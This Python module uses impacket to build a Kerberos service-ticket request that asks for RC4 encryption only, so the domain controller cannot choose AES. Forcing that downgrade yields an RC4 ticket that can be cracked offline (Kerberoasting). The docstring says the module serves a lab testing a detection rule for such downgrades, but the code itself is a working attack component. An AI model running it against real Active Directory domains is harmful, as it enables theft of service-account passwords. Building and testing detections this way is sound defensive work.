"""RC4-only Kerberoasting ticket request.

impacket's getKerberosTGS() asks for several encryption types with RC4 first. On a 2026-hardened DC whose
service accounts allow RC4 + AES (msDS-SupportedEncryptionTypes 0x1C), the KDC then issues an AES ticket
(0x12), because it picks the strongest type both sides support, not the first one listed. The detection the
lab is built around (WIN-KERB-001) keys on the RC4 *downgrade* (0x17), so the attacker must request RC4 only.

This builds the TGS-REQ by hand with a single etype (rc4_hmac / 23), exactly as a real Kerberoasting tool
does, and returns the raw TGS-REP. It is a trimmed copy of impacket.krb5.kerberosv5.getKerberosTGS with the
etype list forced to RC4; everything else (authenticator, key usages) is unchanged.
"""

import datetime

from impacket.krb5 import constants
from impacket.krb5.asn1 import AP_REQ, AS_REP, TGS_REP, TGS_REQ, Authenticator, seq_set, seq_set_iter
from impacket.krb5.kerberosv5 import sendReceive
from impacket.krb5.types import KerberosTime, Principal, Ticket
from pyasn1.codec.der import decoder, encoder
from pyasn1.type.univ import noValue

RC4 = int(constants.EncryptionTypes.rc4_hmac.value)   # 23 == 0x17


def request_rc4_tgs(spn: str, domain: str, kdc_host: str, tgt: bytes, cipher, session_key) -> bytes:
    """Ask the KDC for a service ticket for `spn`, requesting RC4 only. Returns the encoded TGS-REP."""
    realm = domain.upper()
    server = Principal(spn, type=constants.PrincipalNameType.NT_SRV_INST.value)

    try:
        decoded_tgt = decoder.decode(tgt, asn1Spec=AS_REP())[0]
    except Exception:  # noqa: BLE001  (a renewed TGT decodes as TGS_REP, same as impacket does)
        decoded_tgt = decoder.decode(tgt, asn1Spec=TGS_REP())[0]

    ticket = Ticket()
    ticket.from_asn1(decoded_tgt["ticket"])

    ap_req = AP_REQ()
    ap_req["pvno"] = 5
    ap_req["msg-type"] = int(constants.ApplicationTagNumbers.AP_REQ.value)
    ap_req["ap-options"] = constants.encodeFlags([])
    seq_set(ap_req, "ticket", ticket.to_asn1)

    authenticator = Authenticator()
    authenticator["authenticator-vno"] = 5
    authenticator["crealm"] = decoded_tgt["crealm"].asOctets()
    client_name = Principal()
    client_name.from_asn1(decoded_tgt, "crealm", "cname")
    seq_set(authenticator, "cname", client_name.components_to_asn1)
    now = datetime.datetime.now(datetime.timezone.utc)
    authenticator["cusec"] = now.microsecond
    authenticator["ctime"] = KerberosTime.to_asn1(now)

    encoded_authenticator = encoder.encode(authenticator)
    encrypted_authenticator = cipher.encrypt(session_key, 7, encoded_authenticator, None)  # key usage 7
    ap_req["authenticator"] = noValue
    ap_req["authenticator"]["etype"] = cipher.enctype
    ap_req["authenticator"]["cipher"] = encrypted_authenticator

    tgs_req = TGS_REQ()
    tgs_req["pvno"] = 5
    tgs_req["msg-type"] = int(constants.ApplicationTagNumbers.TGS_REQ.value)
    tgs_req["padata"] = noValue
    tgs_req["padata"][0] = noValue
    tgs_req["padata"][0]["padata-type"] = int(constants.PreAuthenticationDataTypes.PA_TGS_REQ.value)
    tgs_req["padata"][0]["padata-value"] = encoder.encode(ap_req)

    req_body = seq_set(tgs_req, "req-body")
    opts = [constants.KDCOptions.forwardable.value, constants.KDCOptions.renewable.value,
            constants.KDCOptions.renewable_ok.value, constants.KDCOptions.canonicalize.value]
    req_body["kdc-options"] = constants.encodeFlags(opts)
    seq_set(req_body, "sname", server.components_to_asn1)
    req_body["realm"] = realm
    req_body["till"] = KerberosTime.to_asn1(now + datetime.timedelta(days=1))
    req_body["nonce"] = int.from_bytes(__import__("os").urandom(4), "big") >> 1
    seq_set_iter(req_body, "etype", (RC4,))   # the whole point: RC4 only, so the KDC cannot pick AES

    return sendReceive(encoder.encode(tgs_req), realm, kdc_host)


def ticket_etype(tgs_rep: bytes) -> int:
    """The encryption type of the issued service ticket (should be 23/0x17 for a successful RC4 roast)."""
    rep = decoder.decode(tgs_rep, asn1Spec=TGS_REP())[0]
    return int(rep["ticket"]["enc-part"]["etype"])
